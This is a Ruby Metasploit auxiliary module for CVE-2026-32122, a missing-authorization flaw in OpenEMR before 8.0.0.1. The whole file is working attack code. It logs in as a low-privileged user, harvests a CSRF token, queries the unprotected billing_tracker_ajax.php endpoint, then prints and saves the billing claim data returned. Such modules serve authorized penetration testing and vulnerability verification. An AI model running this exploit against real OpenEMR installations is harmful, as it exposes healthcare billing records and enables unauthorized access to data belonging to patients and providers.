##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.1 Claim File Tracker AJAX Missing Authorization',
        'Description' => %q{
          Missing function-level authorization (CWE-862) in OpenEMR prior to 8.0.0.1.
          The Claim File Tracker UI (interface/billing/billing_tracker.php) enforces the
          acct/eob|bill ACL, but its data backend library/ajax/billing_tracker_ajax.php
          enforces only a CSRF token with no ACL. Any authenticated user can read billing
          claim-file metadata (x12 partners, filenames, claim IDs, transmission status).

          This module authenticates as a low-privileged OpenEMR user, drives the two-phase
          login (login POST -> main.php?token_main finalize), harvests a session
          csrf_token_form, and issues the AJAX request. The ACL-gated UI page denies the
          low-privileged user while the AJAX backend returns valid JSON to the same user,
          demonstrating the missing function-level access control differentially.
        },
        'Author' => [
          'Rezwanul Haque', # original PoC author
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-32122']
        ],
        'DisclosureDate' => '2026-03-11',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username (low-privileged)', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default'])
      ]
    )
  end

  # Merge Set-Cookie values from a response into the running jar (by name),
  # mirroring how a requests.Session accumulates cookies across the whole flow.
  def merge_cookies(jar, res)
    return jar unless res

    raw = res.get_cookies.to_s
    raw.split(/;\s*/).each do |pair|
      next unless pair.include?('=')

      name, value = pair.split('=', 2)
      name = name.to_s.strip
      next if name.empty?

      jar[name] = value
    end
    jar
  end

  def cookie_string(jar)
    jar.map { |k, v| "#{k}=#{v}" }.join('; ')
  end

  def login
    jar = {}

    # Phase 0: seed the PHP session via the login screen
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login_screen.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    unless res
      print_error('No response from target when seeding session (login_screen.php).')
      return nil
    end
    merge_cookies(jar, res)

    # Phase 1: submit the login
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie_string(jar),
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => datastore['SITE'],
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response from target during login POST.')
      return nil
    end

    location = res.headers['Location'].to_s

    if location =~ /login_screen\.php/i || location =~ /error=1/i ||
       res.body.to_s =~ /login_screen\.php/i || res.body.to_s =~ /error=1/i
      print_error('Login failed (invalid credentials or site).')
      return nil
    end

    # Session id may rotate after login; accumulate (do not replace) cookies
    merge_cookies(jar, res)

    # Phase 2 (two-phase login, OpenEMR 7.0.3+): finalize via main.php?token_main
    unless location =~ /token_main/i
      print_error("Login did not return the token_main redirect; session not authenticated. Location: #{location}")
      return nil
    end

    final_uri = location
    final_uri = normalize_uri(target_uri.path, location) unless location =~ %r{^https?://} || location.start_with?('/')

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => location.start_with?('/') ? location : final_uri,
      'cookie' => cookie_string(jar)
    )

    unless res
      print_error('No response when finalizing session (main.php?token_main).')
      return nil
    end

    merge_cookies(jar, res)

    print_good("Authenticated as '#{datastore['USERNAME']}' and finalized session.")
    jar
  end

  def fetch_csrf_token(jar)
    [
      normalize_uri(target_uri.path, 'interface', 'main', 'finder', 'dynamic_finder.php')
    ].each do |uri|
      res = send_request_cgi(
        'method' => 'GET',
        'uri' => uri,
        'cookie' => cookie_string(jar),
        'vars_get' => { 'site' => datastore['SITE'] }
      )
      next unless res && res.body

      merge_cookies(jar, res)

      body = res.body
      if body =~ /name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/i
        return Regexp.last_match(1)
      elsif body =~ /value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/i
        return Regexp.last_match(1)
      end
    end
    nil
  end

  def run
    jar = login
    return unless jar

    csrf = fetch_csrf_token(jar)
    if csrf.nil? || csrf.empty?
      print_error('Could not harvest csrf_token_form; cannot query the CSRF-gated endpoint.')
      return
    end
    print_status("Harvested csrf_token_form: #{csrf}")

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'library', 'ajax', 'billing_tracker_ajax.php'),
      'cookie' => cookie_string(jar),
      'vars_get' => {
        'site' => datastore['SITE'],
        'csrf_token_form' => csrf
      }
    )

    unless res
      print_error('No response from billing_tracker_ajax.php.')
      return
    end

    body = res.body.to_s

    fail_markers = ['login_screen.php', 'csrfNotVerified', 'not authorized', 'Access denied']
    fail_markers.each do |marker|
      if body.include?(marker)
        print_error("Request rejected (marker: '#{marker}') -- endpoint appears to enforce access control here.")
        return
      end
    end

    if body.include?('Site ID is missing') || body =~ /session.?timeout/i
      print_error('Response indicates missing site ID or a session timeout; not a valid confirmation.')
      return
    end

    unless body.include?('{"data"')
      print_error('Response did not contain the expected JSON data structure; vulnerability not confirmed.')
      return
    end

    print_good('CVE-2026-32122 confirmed: low-privileged user received authorized-only billing JSON from billing_tracker_ajax.php.')
    print_good("Disclosed data (truncated): #{body[0, 500]}")

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: 'OpenEMR Claim File Tracker AJAX Missing Authorization (CVE-2026-32122)',
      refs: references,
      info: "Low-priv user '#{datastore['USERNAME']}' read billing_tracker_ajax.php JSON"
    )

    path = store_loot(
      'openemr.billing_tracker',
      'application/json',
      rhost,
      body,
      'billing_tracker_ajax.json',
      'OpenEMR Claim File Tracker AJAX response (CVE-2026-32122)'
    )
    print_good("Response stored in: #{path}")
  end
end
